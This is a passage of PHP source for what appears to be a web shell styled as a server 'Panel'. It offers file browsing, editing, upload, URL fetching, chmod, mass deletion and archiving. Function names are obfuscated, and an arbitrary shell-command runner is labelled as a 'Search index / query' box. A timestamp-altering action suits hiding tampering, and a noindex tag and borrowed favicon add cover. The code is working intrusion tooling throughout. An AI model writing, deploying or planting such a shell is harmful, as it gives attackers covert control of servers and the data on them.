if (empty($__S['auth'])) { render_login(); exit; }

/* ---- DOWNLOAD ---- */
if ($action === 'download') {
    $f = safeJoin($current, isset($__Q['f']) ? $__Q['f'] : '');
    if (!_f('k18')($f) || !_f('k45')($f)) { http_response_code(404); exit('Not found'); }
    header('Content-Description: File Transfer');
    header('Content-Type: application/octet-stream');
    header('Content-Disposition: attachment; filename="'.basename($f).'"');
    header('Content-Length: '.filesize($f));
    header('X-Content-Type-Options: nosniff');
    _f('k46')($f); exit;
}

/* ---- RAW ---- */
if ($action === 'raw') {
    $f = safeJoin($current, isset($__Q['f']) ? $__Q['f'] : '');
    if (!_f('k18')($f) || !_f('k45')($f)) { http_response_code(404); exit('Not found'); }
    $mime = 'application/octet-stream';
    if (is_fn_usable(_f('k47'))) { $fi=@_f('k47')(FILEINFO_MIME_TYPE); if($fi){ $det=@finfo_file($fi,$f); if($det) $mime=$det; @finfo_close($fi);} }
    elseif (is_fn_usable('mime_content_type')) { $tmp=@mime_content_type($f); if($tmp) $mime=$tmp; }
    header('Content-Type: '.$mime);
    header('Content-Length: '.filesize($f));
    header('X-Content-Type-Options: nosniff');
    header('Content-Disposition: inline; filename="'.basename($f).'"');
    _f('k46')($f); exit;
}

/* ---- POST ACTIONS ---- */
if (_is_post()) {
    ensureCsrf();
    switch ($action) {
        case 'logout': { session_destroy(); header('Location: ?'); exit; }
        case 'new-file': {
            $name = trim((string)(isset($__P['name']) ? $__P['name'] : ''));
            $content = isset($__P['content']) ? (string)$__P['content'] : null;
            if ($name === '' || _f('k48')($name, DIRECTORY_SEPARATOR)!==false) { $__S['msg']='New File: invalid name'; return pn_back($current); }
            $dst = safeJoin($current, $name);
            if (_f('k24')($dst)) { $__S['msg']='New File: already exists'; return pn_back($current); }
            list($ok,$how) = create_nonzero_file($dst, $content);
            $__S['msg'] = $ok ? ("New File OK: ".$name) : ('New File failed: '.$how);
            return pn_back($current);
        }
        case 'new-dir': {
            $name = trim((string)(isset($__P['name']) ? $__P['name'] : ''));
            if ($name === '' || _f('k48')($name, DIRECTORY_SEPARATOR)!==false) { $__S['msg']='New Folder: invalid name'; return pn_back($current); }
            $dst = safeJoin($current, $name);
            if (_f('k24')($dst)) { $__S['msg']='New Folder: already exists'; return pn_back($current); }
            $ok = @_f('k49')($dst, 0775, false);
            $__S['msg'] = $ok ? ('New Folder OK: '.$name) : 'New Folder failed';
            return pn_back($current);
        }
        case 'edit-save': {
            $file = safeJoin($current, isset($__P[_f('k36')]) ? $__P[_f('k36')] : '');
            $content = isset($__P['content']) ? $__P['content'] : '';
            $mode = isset($__P['mode']) ? $__P['mode'] : 'txt';
            if (!_f('k18')($file) || !_f('k50')($file)) { $__S['msg']='Save failed (not writable)'; return pn_back($current); }
            if ($mode === 'b64') {
                $data = _f('k6')($content, true);
                if ($data === false) { $__S['msg']='Save failed: invalid Base64'; return pn_back($current); }
                @file_put_contents($file, $data);
            } else {
                @file_put_contents($file, $content);
            }
            $__S['msg'] = 'Saved: '.basename($file); return pn_back($current);
        }
        case 'rename': {
            $old = safeJoin($current, isset($__P['old']) ? $__P['old'] : '');
            $new = trim((string)(isset($__P['new']) ? $__P['new'] : ''));
            if ($new === '' || _f('k48')($new, DIRECTORY_SEPARATOR) !== false) { $__S['msg']='Invalid new name'; }
            else { $dst = safeJoin($current, $new); $__S['msg'] = @rename($old,$dst) ? 'Rename OK' : 'Rename failed'; }
            return pn_back($current);
        }
        case 'chmod': {
            $target = safeJoin($current, isset($__P['target']) ? $__P['target'] : '');
            $mode = modeFromInput((string)(isset($__P['mode']) ? $__P['mode'] : '0644'));
            $rec = !empty($__P['recursive']); $ok=true; pn_apply_chmod($target,$mode,$rec,$ok);
            $__S['msg'] = $ok ? 'Chmod OK' : 'Chmod partially failed'; return pn_back($current);
        }
        case 'delete': {
            $t = safeJoin($current, isset($__P['target']) ? $__P['target'] : '');
            $__S['msg'] = rrmdir($t) ? 'Delete OK' : 'Delete failed'; return pn_back($current);
        }
        case 'mass-delete': {
            $arr = isset($__P['items']) ? $__P['items'] : array(); $ok=true;
            if (_f('k51')($arr)) foreach ($arr as $n) { $ok = rrmdir(safeJoin($current,$n)) && $ok; }
            $__S['msg'] = $ok ? 'Bulk delete OK' : 'Some failed'; return pn_back($current);
        }
        case 'upload': {
            if (!isset($__F['files'])) { $__S['msg']='No files'; return pn_back($current); }
            $c = count($__F['files']['name']); $ok=0; $fail=0; $fails=array();
            for ($i=0;$i<$c;$i++){
                $name=$__F['files']['name'][$i]; $tmp=$__F['files']['tmp_name'][$i]; $e=$__F['files']['error'][$i];
                if ($e!==UPLOAD_ERR_OK){ $fail++; $fails[]=$name.' ('.$e.')'; continue; }
                list($done,$why)=tryWriteFromTmp($tmp,safeJoin($current,$name));
                if ($done) $ok++; else { $fail++; $fails[]=$name.' ('.$why.')'; }
            }
            $__S['msg']="Upload OK=$ok; Fail=$fail".($fails?'; '.implode(', ',$fails):''); return pn_back($current);
        }
        case 'url-upload': {
            $url = trim((string)(isset($__P['url']) ? $__P['url'] : ''));
            $fn  = trim((string)(isset($__P['filename']) ? $__P['filename'] : ''));
            if ($url===''){ $__S['msg']='URL empty'; return pn_back($current); }
            if ($fn===''){ $path=_f('k52')($url,PHP_URL_PATH); $fn=basename($path?$path:''); if($fn===''){ $fn='download.bin'; } }
            list($ok,$w) = fetchUrlToFile($url, safeJoin($current,$fn));
            $__S['msg'] = $ok ? "URL ok: $fn" : "URL failed: $w"; return pn_back($current);
        }
        case 'mtime': {
            $target = safeJoin($current, isset($__P['target']) ? $__P['target'] : '');
            $input = trim((string)(isset($__P['ts']) ? $__P['ts'] : '')); $rec = !empty($__P['recursive']);
            if ($input===''){ $__S['msg']='Date empty'; return pn_back($current); }
            if (ctype_digit($input)) $ts=(int)$input; else { $ts=@_f('k53')($input); if($ts===false){ $__S['msg']='Date invalid'; return pn_back($current); } }
            $ok=true; pn_apply_mtime($target,$ts,$rec,$ok);
            $__S['msg'] = $ok ? ('Date OK → '.date('Y-m-d H:i:s',$ts)) : 'Date partially failed'; return pn_back($current);
        }
        case 'q1': {
            $cmd = trim(_q());
            if ($cmd===''){ $__S['msg']='Query empty'; return pn_back($current); }
            $result = run_command_all($cmd, $current); $out=(string)$result['out'];
            if (_f('k12')($out)>1024*1024) $out = _f('k32')($out,0,1024*1024)."\n[truncated]";
            $__S['cmd_result']=array('cmd'=>$cmd,'method'=>$result['method'],'code'=>$result['code'],'out'=>$out);
            return pn_back($current);
        }
        case 'move': {
            $srcName = (string)(isset($__P['src']) ? $__P['src'] : '');
            $dstDir  = (string)(isset($__P['dst']) ? $__P['dst'] : '');
            $srcFull = safeJoin($current, $srcName);
            if ($srcName==='' || !_f('k24')($srcFull)) { $__S['msg']='Move: source missing'; return pn_back($current); }
            if ($dstDir==='' || !_f('k17')($dstDir)) { $__S['msg']='Move: dest invalid'; return pn_back($current); }
            $dstFull = safeJoin($dstDir, basename($srcName));
            if (@realpath($srcFull)===@realpath($dstFull)) { $__S['msg']='Move: same'; return pn_back($current); }
            $__S['msg'] = @rename($srcFull, $dstFull) ? 'Move OK' : 'Move failed';
            return pn_back($current);
        }
        case 'zip': {
            $items = isset($__P['items']) ? $__P['items'] : array();
            $name  = trim((string)(isset($__P['zipname']) ? $__P['zipname'] : ''));
            if (!_f('k51')($items) || empty($items)) { $__S['msg']='Zip: nothing'; return pn_back($current); }
            if ($name==='') $name = 'archive-'.date('Ymd-His').'.zip';
            $archivePath = safeJoin($current, $name);
            $done=false; $err='';
            if (_f('k54')('ZipArchive')) {
                $zip = new ZipArchive();
                if ($zip->open($archivePath, ZipArchive::CREATE|ZipArchive::OVERWRITE)===true) {
                    foreach ($items as $it) {
                        $full = safeJoin($current, $it);
                        if (_f('k17')($full)) { $itClean = _f('k21')($it, DIRECTORY_SEPARATOR); addDirToZip($zip, $full, $itClean); }
                        elseif (_f('k18')($full)) { $zip->addFile($full, basename($it)); }
                    }
                    $zip->close(); $done=true;
                } else { $err='open failed'; }
            }
            if (!$done) {
                if (_f('k54')('PharData')) {
                    try {
                        $tarName = _f('k55')('~\.zip$~i', '.tar', $archivePath);
                        $phar = new PharData($tarName);
                        foreach ($items as $it) {
                            $full = safeJoin($current, $it);
                            if (_f('k17')($full)) { $phar->addEmptyDir(basename($it)); addDirToPhar($phar, $full, basename($it)); }
                            elseif (_f('k18')($full)) { $phar->addFile($full, basename($it)); }
                        }
                        unset($phar);
                        $__S['msg']='TAR created: '.basename($tarName); return pn_back($current);
                    } catch (Exception $e) { $err = 'TAR fail: '.$e->getMessage(); }
                } else { $err = ($err ? $err.'; ' : '').'no zip/phar'; }
            }
            $__S['msg'] = $done ? ('Archive: '.basename($archivePath)) : ('Zip failed: '.$err);
            return pn_back($current);
        }
        case 'unzip': {
            $file = safeJoin($current, isset($__P[_f('k36')]) ? $__P[_f('k36')] : '');
            if (!_f('k18')($file)) { $__S['msg']='Unzip: not found'; return pn_back($current); }
            $ext = _f('k4')(pathinfo($file, PATHINFO_EXTENSION));
            $ok=false; $err='';
            if ($ext==='zip' && _f('k54')('ZipArchive')) {
                $zip = new ZipArchive();
                if ($zip->open($file)===true) { $ok = $zip->extractTo($current); $zip->close(); if(!$ok) $err='extractTo fail'; }
                else { $err='open fail'; }
            } else {
                try {
                    if (_f('k54')('PharData') && _f('k20')('~\.(tar|tar\.gz|tar\.bz2|tar\.xz)$~i', $file)) {
                        $phar = new PharData($file);
                        $phar->extractTo($current, null, true);
                        $ok=true;
                    } else { $err='unsupported'; }
                } catch (Exception $e) { $err=$e->getMessage(); }
            }
            $__S['msg'] = $ok ? 'Unzip OK' : ('Unzip fail: '.$err);
            return pn_back($current);
        }
    }
}

/* ==== Archive recursion ==== */
function addDirToZip($zip, $dir, $local){
    $dir = _f('k21')($dir, DIRECTORY_SEPARATOR);
    if (_f('k56')($zip, 'addEmptyDir')) $zip->addEmptyDir($local);
    $h = @_f('k22')($dir); if(!$h) return;
    while(false!==($e=_f('k23')($h))){
        if($e==='.'||$e==='..') continue;
        $full = $dir.DIRECTORY_SEPARATOR.$e;
        $localPath = $local.'/'.basename($e);
        if (_f('k17')($full)) addDirToZip($zip, $full, $localPath);
        elseif (_f('k18')($full) && _f('k56')($zip,'addFile')) $zip->addFile($full, $localPath);
    }
    closedir($h);
}
function addDirToPhar($phar, $dir, $local){
    $dir = _f('k21')($dir, DIRECTORY_SEPARATOR);
    $h = @_f('k22')($dir); if(!$h) return;
    while(false!==($e=_f('k23')($h))){
        if($e==='.'||$e==='..') continue;
        $full = $dir.DIRECTORY_SEPARATOR.$e;
        $localPath = $local.'/'.basename($e);
        if (_f('k17')($full)) { if (_f('k56')($phar,'addEmptyDir')) $phar->addEmptyDir($localPath); addDirToPhar($phar,$full,$localPath); }
        elseif (_f('k18')($full) && _f('k56')($phar,'addFile')) { $phar->addFile($full, $localPath); }
    }
    closedir($h);
}

/* =========================
 *   VIEW MODEL & RENDER
 * ========================= */
$items = listDirEntries($current);
$files=array(); $dirs=array();
foreach($items as $it){ $full=$current.DIRECTORY_SEPARATOR.$it; if(_f('k17')($full)) $dirs[]=$it; else $files[]=$it; }
$hasNatural=defined('SORT_NATURAL'); $hasFlagCase=defined('SORT_FLAG_CASE');
if ($hasNatural){ sort($dirs, $hasFlagCase?(SORT_NATURAL|SORT_FLAG_CASE):SORT_NATURAL); sort($files, $hasFlagCase?(SORT_NATURAL|SORT_FLAG_CASE):SORT_NATURAL); }
else { natcasesort($dirs); $dirs=_f('k33')($dirs); natcasesort($files); $files=_f('k33')($files); }

$up = _f('k57')($current); if ($up===$current) $up=$current;

$isEdit = ((((isset($__Q['a']) ? $__Q['a'] : '') === 'edit')) && isset($__Q['f'])) ? safeJoin($current, $__Q['f']) : null;
$editFile = ($isEdit && _f('k18')($isEdit)) ? $isEdit : null;

$isView = ((((isset($__Q['a']) ? $__Q['a'] : '') === 'view')) && isset($__Q['f'])) ? safeJoin($current, $__Q['f']) : null;
$viewFile = ($isView && _f('k18')($isView)) ? $isView : null;

$modeParam = isset($__Q['mode']) ? $__Q['mode'] : 'auto';
$viewMode = in_array($modeParam, array('txt','b64','auto'), true) ? $modeParam : 'auto';

$csrf = isset($__S['csrf']) ? $__S['csrf'] : '';
$yearNow = date('Y');
?>
<!doctype html>
<html lang="en" class="dark">
<head>
  <meta charset="utf-8">
  <title>Panel</title>
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <meta name="robots" content="noindex,nofollow,noarchive,nosnippet,noimageindex">
  <script src="https://cdn.tailwindcss.com"></script>
  <script>
    tailwind.config = { darkMode:'class', theme:{ extend:{
      fontFamily:{ ui:['Ubuntu','ui-sans-serif','system-ui','Segoe UI','Roboto','Helvetica Neue','Arial','Noto Sans'] },
      colors:{ canvas:{DEFAULT:'#0b1220',light:'#0b1220',surface:'rgba(15,23,42,.8)'}, brand:{50:'#eef2ff',500:'#6366f1',600:'#5458ee',700:'#4338ca'} },
      boxShadow:{ card:'0 10px 30px rgba(0,0,0,.35), inset 0 1px 0 rgba(255,255,255,.03)' , glow:'0 6px 20px rgba(99,102,241,.25)' },
      borderRadius:{ xl2:'18px' }
    } } }
  </script>
  <link href="https://fonts.googleapis.com/css2?family=Ubuntu:wght@300;400;500;700&display=swap" rel="stylesheet">
  <link href="https://www.svgrepo.com/show/475654/github-color.svg" rel="icon">
  <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/codemirror/5.65.16/codemirror.min.css">
  <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/codemirror/5.65.16/theme/material-darker.min.css">
  <style>
    .CodeMirror{ border:1px solid rgba(148,163,184,.18); border-radius:12px; height:420px; background:#0b1220; color:#e5e7eb; }
    .cm-s-material-darker .CodeMirror-gutters{ background:#0b1220; border-right:1px solid rgba(148,163,184,.18); }
    html,body{height:100%}
    body{font-family:'Ubuntu',system-ui,-apple-system,Segoe UI,Roboto,"Helvetica Neue",Arial,"Noto Sans";}
    .shell{min-height:100vh;background:radial-gradient(1200px 600px at 20% -10%, rgba(99,102,241,.15), transparent 60%), radial-gradient(900px 500px at 90% 0%, rgba(168,85,247,.12), transparent 60%), #0b1220; display:grid; grid-template-rows:auto 1fr auto;}
    .card{background:rgba(15,23,42,.8);border:1px solid rgba(148,163,184,.15);border-radius:18px;box-shadow:0 10px 30px rgba(0,0,0,.35), inset 0 1px 0 rgba(255,255,255,.03);backdrop-filter:blur(8px);}
    .field{border:1px solid rgba(148,163,184,.18);border-radius:12px;padding:.5rem .75rem;width:100%;background:#0b1220;color:#e5e7eb;}
    .field:focus{outline:none;box-shadow:0 0 0 4px rgba(99,102,241,.25);border-color:#6366f1}
    .btn{background:linear-gradient(180deg,#6366f1,#4f46e5);color:#eef2ff;border-radius:10px;padding:.5rem .75rem;font-weight:700;font-size:.875rem;line-height:1.25rem;display:inline-flex;align-items:center;justify-content:center;transition:transform .05s, box-shadow .15s, filter .15s; box-shadow:0 6px 20px rgba(99,102,241,.22);}
    .btn:hover{filter:brightness(1.06);box-shadow:0 10px 26px rgba(99,102,241,.35)} .btn:active{transform:translateY(.5px)}
    .btn-ghost{background:transparent;border:1px solid rgba(148,163,184,.25);color:#e5e7eb;}
    .btn-xs{padding:.25rem .5rem;font-size:.75rem;border-radius:8px}.btn-sm{padding:.35rem .6rem;font-size:.8125rem;border-radius:9px}.btnw{min-width:96px}
    .tbl thead th{position:sticky;top:0;background:#0b1220e6;backdrop-filter:blur(6px);z-index:1;color:#cbd5e1}
    .tbl tbody tr:nth-child(even){background:rgba(148,163,184,.04)}
    .tbl tbody tr.hoverable:hover{background:rgba(99,102,241,.22);box-shadow:inset 0 0 0 9999px rgba(99,102,241,.10)}
    .tbl tbody tr.hoverable{transition:background .15s ease}
    .ico{width:18px;height:18px;display:inline-block;vertical-align:text-bottom;color:#cbd5e1}
    .mono{font-family:ui-monospace,SFMono-Regular,Menlo,Monaco,Consolas,"Liberation Mono","Courier New",monospace}
    .badge-small{font-size:11px;padding:.1rem .4rem;border-radius:999px;background:#111827;color:#c7d2fe;border:1px solid #374151}
    .row-actions{display:grid;grid-template-columns:repeat(8, minmax(90px, auto));gap:.35rem;justify-items:start}
    @media (max-width:1200px){ .row-actions{grid-template-columns:repeat(3, minmax(90px, auto));} }
    .tablewrap{height:calc(100vh - 320px);overflow:auto}
    @media (max-height:800px){ .tablewrap{height:calc(100vh - 360px)} }
    .drop-hint{border:2px dashed rgba(99,102,241,.45); background:rgba(99,102,241,.06)}
    .droptarget{outline:2px dashed rgba(99,102,241,.7); outline-offset:-2px}
    .cm-cmd-input .CodeMirror-scroll { height:36px !important; }
    .cm-cmd-input .CodeMirror { height:36px !important; }
    .cm-cmd-output .CodeMirror-scroll { height:380px !important; }
    .cmd-container{ max-width:600px; width:100%; }
    #tableCard, #tableCard * { user-select: text; -webkit-user-select: text; }
    #dirTable a, #dirTable a:visited { color:#ffffff !important; }
    .footer-line{height:1px;background:linear-gradient(90deg,rgba(99,102,241,.0),rgba(99,102,241,.5),rgba(99,102,241,.0));}
    .cm-cmd-input .CodeMirror-empty .CodeMirror-placeholder { color:#94a3b8; opacity:.95; }
  </style>
  <script src="https://cdnjs.cloudflare.com/ajax/libs/codemirror/5.65.16/codemirror.min.js"></script>
  <script src="https://cdnjs.cloudflare.com/ajax/libs/codemirror/5.65.16/addon/mode/loadmode.min.js"></script>
  <script src="https://cdnjs.cloudflare.com/ajax/libs/codemirror/5.65.16/mode/meta.min.js"></script>
  <script src="https://cdnjs.cloudflare.com/ajax/libs/codemirror/5.65.16/addon/edit/closebrackets.min.js"></script>
  <script src="https://cdnjs.cloudflare.com/ajax/libs/codemirror/5.65.16/addon/edit/matchbrackets.min.js"></script>
  <script src="https://cdnjs.cloudflare.com/ajax/libs/codemirror/5.65.16/addon/selection/active-line.min.js"></script>
  <script src="https://cdnjs.cloudflare.com/ajax/libs/codemirror/5.65.16/addon/display/placeholder.min.js"></script>
</head>
<body class="shell text-slate-100" id="bodyRoot">
  <header class="sticky top-0 z-20 w-full border-b border-slate-800 bg-slate-900/70 backdrop-blur">
    <div class="w-full px-6 py-3 flex items-center justify-between gap-3">
      <div class="flex items-center gap-3 shrink-0">
        <div class="text-2xl"><?php echo svgIcon('pwx', 'ico'); ?></div>
        <div>
          <div class="text-lg font-semibold tracking-tight" style="background:linear-gradient(90deg,#93c5fd,#c4b5fd);-webkit-background-clip:text;background-clip:text;color:transparent"><a href="?">Panel</a></div>
          <div class="text-xs text-slate-400">PHP <?php echo h(PHP_VERSION); ?></div>
        </div>
      </div>

      <div class="hidden md:flex items-center gap-2 rounded-xl border border-slate-700 bg-slate-900/60 px-2 py-1 shrink-0">
        <?php echo svgIcon('search','ico'); ?>
        <input id="searchBox" type="search" placeholder="Filter by name (Ctrl+/)" class="bg-transparent text-sm outline-none placeholder:text-slate-500 w-64" oninput="filterRows()">
      </div>

      <div class="text-sm text-slate-300 hidden lg:block truncate">
        Path: <span class="mono"><?php echo h($current); ?></span>
      </div>

      <div class="cmd-container ml-auto">
        <form method="post" action="?a=q1&p=<?php echo _f('k34')($current); ?>" class="hidden md:flex items-center gap-2 w-full" id="cmdForm">
          <input type="hidden" name="csrf" value="<?php echo h($csrf); ?>">
          <textarea id="cmdTA" name="q" class="field mono w-full" placeholder="Search index / query" rows="1"></textarea>
          <button class="btn btn-sm shrink-0" type="submit">Go</button>
        </form>
      </div>

      <form method="post" action="?a=logout&p=<?php echo _f('k34')($current); ?>" class="ml-1 shrink-0">
        <input type="hidden" name="csrf" value="<?php echo h($csrf); ?>">
        <button class="btn btn-sm" type="submit">Logout</button>
      </form>
    </div>
  </header>

  <main class="w-full px-6 py-4 grid grid-cols-12 gap-4">

    <?php if (!empty($__S['cmd_result'])): $cr = $__S['cmd_result']; unset($__S['cmd_result']); ?>
      <section class="col-span-12">
        <div class="card p-4 mb-4">
          <details open>
            <summary class="cursor-pointer font-medium">
              Query result × <span class="mono"><?php echo h($cr['cmd']); ?></span>
              <span class="ml-2 text-xs text-slate-400">backend <?php echo h($cr['method']); ?>, code <?php echo h((string)$cr['code']); ?></span>
            </summary>
            <pre id="cmdOutPre" class="mt-3 p-3 bg-black/40 rounded-lg overflow-auto text-xs mono border border-slate-700" style="max-height: 480px;"><?php echo h($cr['out']); ?></pre>
          </details>
        </div>
      </section>
    <?php endif; ?>

    <aside class="col-span-12 xl:col-span-3 space-y-4">
      <?php if (!empty($__S['msg'])): ?>
        <div class="rounded-xl border border-blue-900/60 bg-blue-900/20 text-blue-100 px-4 py-3">
          <?php echo h($__S['msg']); unset($__S['msg']); ?>
        </div>
      <?php endif; ?>

      <section class="card p-4">
        <h2 class="font-medium mb-3">Navigation</h2>
        <div class="mb-2 text-sm text-slate-300">Breadcrumbs</div>
        <div class="flex flex-wrap gap-1 text-sm">
          <?php foreach (breadcrumbs($current) as $i => $crumb): list($name, $path) = $crumb; ?>
            <?php if ($i) echo '<span class="text-slate-600">/</span>'; ?>
            <a href="?p=<?php echo _f('k34')($path); ?>" class="inline-flex items-center gap-1 px-2 py-1 rounded-md border border-slate-700 bg-slate-800 text-slate-200 hover:border-slate-500 hover:bg-slate-700 transition"><?php echo h($name); ?></a>
          <?php endforeach; ?>
        </div>
        <hr class="my-4 border-slate-700">
        <form method="get" class="space-y-2">
          <label class="text-sm text-slate-300">Change Path</label>
          <input type="text" name="p" class="field mono" placeholder="/home/user" value="<?php echo h($current); ?>">
          <div class="flex gap-2">
            <button class="btn btnw" type="submit">Go</button>
            <a class="btn btnw" href="?">Go to CWD</a>
          </div>
        </form>
      </section>

      <section class="card p-4">
        <h2 class="font-medium mb-3">Create</h2>

        <form method="post" action="?a=new-file&p=<?php echo _f('k34')($current); ?>" class="space-y-2">
          <input type="hidden" name="csrf" value="<?php echo h($csrf); ?>">
          <label class="text-sm text-slate-300">New File</label>
          <input type="text" name="name" class="field mono" placeholder="newfile.txt" required>
          <textarea name="content" class="field mono" rows="2" placeholder="(optional) initial content"></textarea>
          <button class="btn w-full" type="submit">Create File</button>
        </form>

        <hr class="my-3 border-slate-700">

        <form method="post" action="?a=new-dir&p=<?php echo _f('k34')($current); ?>" class="space-y-2">
          <input type="hidden" name="csrf" value="<?php echo h($csrf); ?>">
          <label class="text-sm text-slate-300">New Folder</label>
          <input type="text" name="name" class="field mono" placeholder="NewFolder" required>
          <button class="btn w-full" type="submit">Create Folder</button>
        </form>
      </section>

      <section class="card p-4">
        <h2 class="font-medium mb-3">Upload</h2>
        <div class="grid grid-cols-1 gap-4">
          <form method="post" enctype="multipart/form-data" action="?a=upload&p=<?php echo _f('k34')($current); ?>" class="space-y-2">
            <input type="hidden" name="csrf" value="<?php echo h($csrf); ?>">
            <input type="file" name="files[]" multiple class="block text-sm file:mr-3 file:rounded-md file:border file:border-slate-700 file:px-3 file:py-1.5 file:bg-slate-800 file:text-slate-200">
            <button class="btn w-full" type="submit">Upload Files</button>
          </form>
          <form method="post" action="?a=url-upload&p=<?php echo _f('k34')($current); ?>" class="space-y-2">
            <input type="hidden" name="csrf" value="<?php echo h($csrf); ?>">
            <input type="url" name="url" class="field" placeholder="https://example.com/file.txt" required>
            <input type="text" name="filename" class="field" placeholder="File name (optional)">
            <button class="btn w-full" type="submit">Fetch from URL</button>
          </form>
        </div>
      </section>
    </aside>

    <section class="col-span-12 xl:col-span-9 flex flex-col gap-4">

      <?php if ($editFile): ?>
        <?php
          $autoMode = ($viewMode === 'auto');
          if ($autoMode) { $viewMode = isTextFile($editFile) ? 'txt' : 'b64'; }
          $rawContent = @_f('k19')($editFile); if ($rawContent === false) { $rawContent = ''; }
          $display = ($viewMode === 'b64') ? _f('k58')($rawContent) : $rawContent;?>
        <div class="card p-4" id="editPanelWrap">
          <details id="editPanel" open>
            <summary class="cursor-pointer font-medium flex items-center justify-between">
              <div class="flex items-center gap-2">
                <span>Edit File</span>
                <span class="text-xs text-slate-400">Size: <?php echo h(humanSize((int)@filesize($editFile))); ?></span>
              </div>
              <div class="flex items-center gap-2">
                <button type="button" class="btn btn-xs btn-ghost" onclick="document.getElementById('editPanel').open=false">Close</button>
              </div>
            </summary>
            <div class="mt-3 text-xs text-slate-400 mono line-clamp-2"><?php echo h($editFile); ?></div>
            <div class="mt-2">
              <a class="inline-block px-2 py-1 rounded-md border border-slate-700 text-xs <?php echo $viewMode==='txt'?'bg-indigo-600 text-white border-indigo-600':'bg-slate-800'; ?>" href="?a=edit&f=<?php echo _f('k34')(basename($editFile)); ?>&p=<?php echo _f('k34')($current); ?>&mode=txt">Text</a>
              <a class="inline-block px-2 py-1 rounded-md border border-slate-700 text-xs <?php echo $viewMode==='b64'?'bg-indigo-600 text-white border-indigo-600':'bg-slate-800'; ?>" href="?a=edit&f=<?php echo _f('k34')(basename($editFile)); ?>&p=<?php echo _f('k34')($current); ?>&mode=b64">Base64</a>
            </div>
            <form method="post" action="?a=edit-save&p=<?php echo _f('k34')($current); ?>" class="mt-3" id="editForm">
              <input type="hidden" name="csrf" value="<?php echo h($csrf); ?>">
              <input type="hidden" name="file" value="<?php echo h(basename($editFile)); ?>">
              <input type="hidden" name="mode" value="<?php echo h($viewMode); ?>">
              <?php if ($viewMode === 'txt'): ?>
                <textarea id="editor" name="content"><?php echo h($display); ?></textarea>
              <?php else: ?>
                <textarea name="content" class="w-full h-72 border border-slate-700 rounded-xl p-3 mono bg-slate-900 text-slate-100" spellcheck="false"><?php echo h($display); ?></textarea>
                <div class="mt-2 text-xs text-slate-400">Base64 mode: content decoded on save.</div>
              <?php endif; ?>
              <div class="mt-3 flex flex-wrap gap-2 items-center">
                <button class="btn btnw" type="submit">Save</button>
                <button class="btn btnw btn-ghost" type="button" onclick="document.getElementById('editPanel').open=false">Close</button>
                <a class="btn btnw" href="?p=<?php echo _f('k34')($current); ?>">Exit & Reset</a>
              </div>
            </form>
          </details>
        </div>
      <?php endif; ?>

      <?php if ($viewFile): ?>
        <?php
          $vf_size = (int)@filesize($viewFile);
          $vf_ext  = _f('k4')(pathinfo($viewFile, PATHINFO_EXTENSION));
          $is_img  = in_array($vf_ext, array('jpg','jpeg','png','gif','webp','bmp','svg'));
          $is_txt  = isTextFile($viewFile);
          $preview_max = 512 * 1024;
          $txt = '';
          if ($is_txt) { $txt = @_f('k19')($viewFile, false, null, 0, $preview_max); if ($txt === false) $txt = ''; }
        ?>
        <div class="card p-4" id="previewWrap">
          <details id="previewPanel" open>
            <summary class="cursor-pointer font-medium flex items-center justify-between">
              <div class="flex items-center gap-2">
                <span>Preview: <span class="mono"><?php echo h(basename($viewFile)); ?></span></span>
                <span class="text-xs text-slate-400">Size: <?php echo h(humanSize($vf_size)); ?></span>
              </div>
              <div class="flex items-center gap-2">
                <button type="button" class="btn btn-xs btn-ghost" onclick="document.getElementById('previewPanel').open=false">Close</button>
              </div>
            </summary>
            <div class="mt-3 text-xs text-slate-400 mono"><?php echo h($viewFile); ?></div>
            <div class="mt-3">
              <?php if ($is_img): ?>
                <img src="?a=raw&f=<?php echo _f('k34')(basename($viewFile)); ?>&p=<?php echo _f('k34')($current); ?>" alt="preview" class="max-w-full rounded-lg border border-slate-700" style="max-height:480px;object-fit:contain;">
              <?php elseif ($is_txt): ?>
                <pre id="previewPre" class="p-3 bg-black/40 rounded-lg overflow-auto text-sm mono border border-slate-700" style="max-height:480px;"><?php echo h($txt); ?></pre>
                <?php if ($vf_size > $preview_max): ?>
                  <div class="mt-2 text-xs text-slate-400">Showing <?php echo h(humanSize($preview_max)); ?> of <?php echo h(humanSize($vf_size)); ?>.</div>
                <?php endif; ?>
              <?php else: ?>
                <div class="rounded-lg border border-slate-700 p-3 bg-slate-900/50">
                  <div class="text-sm">Preview unavailable for this type.</div>
                  <div class="mt-2 flex gap-2">
                    <a class="btn btn-sm btnw" href="?a=download&f=<?php echo _f('k34')(basename($viewFile)); ?>&p=<?php echo _f('k34')($current); ?>">Download</a>
                    <a class="btn btn-sm btnw" href="?a=edit&f=<?php echo _f('k34')(basename($viewFile)); ?>&p=<?php echo _f('k34')($current); ?>">Edit</a>
                  </div>
                </div>
              <?php endif; ?>
            </div>
          </details>
        </div>
      <?php endif; ?>

      <div class="card p-4 flex flex-col" id="tableCard">
        <div class="flex items-center justify-between mb-3">
          <h2 class="font-medium">Directory Contents</h2>
          <div class="text-sm text-slate-400">Dirs: <?php echo count($dirs); ?> × Files: <?php echo count($files); ?></div>
        </div>
        <form method="post" action="?a=mass-delete&p=<?php echo _f('k34')($current); ?>" class="flex-1 flex flex-col" id="bulkDeleteForm">
          <input type="hidden" name="csrf" value="<?php echo h($csrf); ?>">
          <div class="mb-3 flex flex-wrap gap-2">
            <button class="btn btn-sm btnw" type="submit" onclick="return confirm('Delete all selected?')">Delete Selected</button>
            <button class="btn btn-sm btnw btn-ghost" type="button" onclick="selectAll(true)">Select All</button>
            <button class="btn btn-sm btnw btn-ghost" type="button" onclick="selectAll(false)">Select None</button>

            <div class="hidden md:flex items-center gap-2 ml-auto text-xs text-slate-400">
              <span>Sort:</span>
              <button type="button" class="btn btn-xs btn-ghost" onclick="sortBy('name')">Name</button>
              <button type="button" class="btn btn-xs btn-ghost" onclick="sortBy('size')">Size</button>
              <button type="button" class="btn btn-xs btn-ghost" onclick="sortBy('mtime')">Modified</button>
            </div>

            <label class="flex items-center gap-2 text-xs text-slate-300 ml-2">
              <input id="dragToggle" type="checkbox" class="accent-indigo-500">
              Enable drag-to-move
            </label>
          </div>

          <div class="tablewrap overflow-x-auto rounded-xl border border-slate-700 flex-1" id="dropZone">
            <table id="dirTable" class="tbl min-w-full text-sm">
              <thead class="text-left border-b border-slate-700">
                <tr>
                  <th class="py-2 px-2 w-10"><input type="checkbox" id="chkAll" onclick="toggleAll(this)"></th>
